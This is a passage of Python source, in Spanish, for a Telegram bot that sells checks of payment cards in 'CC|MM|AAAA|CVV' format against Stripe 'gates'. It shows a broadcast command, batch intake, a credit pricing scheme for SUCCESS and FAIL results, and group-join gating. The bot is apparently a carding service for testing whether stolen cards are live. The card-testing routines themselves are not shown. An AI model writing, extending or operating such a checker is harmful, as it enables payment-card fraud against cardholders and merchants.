            f"• <b>Cambio:</b> <code>{signo_str}</code> créditos\n"
            f"• <b>Tu nuevo saldo:</b> <b>{formatear_saldo(nuevo_saldo)}</b> créditos",
            parse_mode="HTML"
        )
    except Exception:
        pass


@bot.message_handler(commands=["anuncio", "broadcast"])
def cmd_anuncio(message):
    if message.from_user.id != PROPIETARIO_ID:
        bot.send_message(message.chat.id, "⛔ Comando exclusivo del propietario.")
        return

    texto_anuncio = ""
    if message.reply_to_message:
        texto_anuncio = message.reply_to_message.text or message.reply_to_message.caption
    else:
        partes = message.text.split(maxsplit=1)
        if len(partes) > 1:
            texto_anuncio = partes[1]

    if not texto_anuncio:
        bot.send_message(
            message.chat.id,
            "⚠️ <b>Uso correcto:</b>\n"
            "• <code>/anuncio Tu mensaje aquí</code>\n"
            "• O responde a un mensaje con <code>/anuncio</code>",
            parse_mode="HTML"
        )
        return

    clientes = cargar_clientes()
    if not clientes:
        bot.send_message(message.chat.id, "❌ No hay usuarios registrados.", parse_mode="HTML")
        return

    enviados = 0
    fallidos = 0
    
    msg_estado = bot.send_message(message.chat.id, "📢 <b>Enviando anuncio masivo...</b>", parse_mode="HTML")

    for uid in list(clientes.keys()):
        try:
            bot.send_message(
                int(uid),
                f"📢 <b>ANUNCIO DEL ADMINISTRADOR</b>\n\n{texto_anuncio}",
                parse_mode="HTML"
            )
            enviados += 1
            time.sleep(0.05)
        except Exception:
            fallidos += 1

    bot.edit_message_text(
        f"✅ <b>ANUNCIO ENVIADO CON ÉXITO</b>\n\n"
        f"• <b>Entregados:</b> {enviados}\n"
        f"• <b>Fallidos:</b> {fallidos}\n"
        f"• <b>Total en BD:</b> {len(clientes)}",
        chat_id=message.chat.id,
        message_id=msg_estado.message_id,
        parse_mode="HTML"
    )


@bot.message_handler(commands=['stop', 'detener', 'parar'])
def cmd_stop_proceso(message):
    user_id = message.from_user.id
    chat_id = message.chat.id
    est = obtener_estado_usuario(user_id)

    with estado_lock:
        est["detener"] = True
        est["en_progreso"] = False
        gate_pendiente_usuario.pop(int(user_id), None)
        hilos_usuarios.pop(user_id, None)

    limpiar_cola_usuario(user_id)

    bot.send_message(chat_id, "🛑 <b>Tu proceso ha sido detenido y tu estado se ha restablecido.</b>", parse_mode="HTML")
    resumen_texto = generar_resumen_proceso(user_id)
    bot.send_message(chat_id, resumen_texto, parse_mode="HTML")
    
    notificar_propietario(f"🛑 <b>Proceso detenido manualmente</b> por @{message.from_user.username or 'Anonimo'} (<code>{user_id}</code>)")


@bot.message_handler(func=lambda m: m.chat.type in ["group", "supergroup"])
def debug_group_id(message):
    print(f"[GRUPO ID] titulo={message.chat.title} | id={message.chat.id}")


@bot.message_handler(content_types=["text", "document"])
def manejar_lote_pendiente(message):
    user_id = message.from_user.id
    with estado_lock:
        gate_name = gate_pendiente_usuario.get(int(user_id))
    if gate_name:
        recibir_datos_lote(message, gate_name)


@bot.callback_query_handler(func=lambda call: True)
def callback_listener(call):
    chat_id = call.message.chat.id
    user_id = call.from_user.id

    try:
        bot.answer_callback_query(call.id)
    except Exception:
        pass

    if call.data == "btn_verificar_grupo":
        if not usuario_en_grupo(user_id):
            bot.send_message(
                chat_id,
                f"⚠️ Aún no detectamos tu ingreso al grupo. Entra aquí primero:\n👉 {GRUPO_INVITE_URL}",
                parse_mode="HTML"
            )
            return
        creado, saldo = registrar_usuario(user_id, call.from_user.username)
        msg = f"👋 ¡Hola {call.from_user.first_name}!\n\n"
        if creado:
            msg += f"🎉 <b>¡Bienvenido! Se te han otorgado {formatear_saldo(CREDITOS_INICIALES)} créditos gratis</b> por registrarte.\n\n"
        msg += f"💰 <b>Tus créditos actuales:</b> {formatear_saldo(saldo)}\n\nUsa el menú para navegar."
        bot.send_message(chat_id, msg, parse_mode="HTML", reply_markup=obtener_menu_principal())
    elif call.data == "btn_check_ccs":
        solicitar_datos_ccs(chat_id, user_id, gate_name="krispy")
    elif call.data == "btn_stripe_charged":
        solicitar_datos_ccs(chat_id, user_id, gate_name="stripe_charged")
    elif call.data == "btn_saldo":
        saldo = obtener_saldo(user_id)
        bot.send_message(chat_id, f"💰 Tienes <b>{formatear_saldo(saldo)}</b> créditos disponibles.", parse_mode="HTML")
    elif call.data == "btn_instrucciones":
        inst = (
            "📖 <b>GUÍA Y SISTEMA DE CRÉDITOS</b>\n\n"
            "💳 <b>Gates Activos:</b> STRIPE AUTH (SIN CARGO) &amp; STRIPE CHARGED ($50 MXN)\n"
            "⚡ <b>Velocidad:</b> Ultra rápida por Peticiones HTTP.\n\n"
            "📌 <b>FORMATO ACEPTADO:</b>\n"
            "Puedes enviar una tarjeta o un archivo <code>.txt</code> en formato:\n"
            "<code>CC|MM|AAAA|CVV</code>\n\n"
            "💡 <i>Si tus datos no están limpios, usa el botón '📌 Formato Correcto' o entra a @filtro_carbon_bot para ordenarlos automáticamente.</i>\n\n"
            "💰 <b>REGLAS DE COBRO DE CRÉDITOS:</b>\n"
            "• 🎁 <b>Bono de Bienvenida:</b> 40 créditos gratis al registrarte (requiere entrar a " + GRUPO_INVITE_URL + ").\n"
            "• ✅ <b>Éxito (SUCCESS):</b> 4 créditos en STRIPE AUTH (SIN CARGO) | 5 créditos en STRIPE CHARGED ($50 MXN).\n"
            "• ❌ <b>Fallo (FAIL):</b> 0 créditos (GRATIS) en STRIPE AUTH (SIN CARGO) | 0.5 créditos en STRIPE CHARGED ($50 MXN).\n"
            "• ⏳ <b>Expiradas / Formato Inválido:</b> Se descartan automáticamente antes de procesar sin costo.\n\n"
            "🔍 <b>COMANDOS DISPONIBLES:</b>\n"
            "• /id (o /me) ➔ Muestra tu ID, usuario y créditos.\n\n"
            "👑 <b>Propietario:</b> @juanper33z"
        )
        bot.send_message(chat_id, inst, parse_mode="HTML")
    elif call.data == "btn_avisar":
        with espera_lock:
            usuarios_espera_alerta.add(chat_id)
        bot.send_message(chat_id, "🔔 Te notificaremos cuando el bot esté libre.", parse_mode="HTML")


if __name__ == "__main__":
    print("🤖 Bot de Telegram (Railway Ready) en marcha...")
    bot.infinity_polling(timeout=20, long_polling_timeout=10)
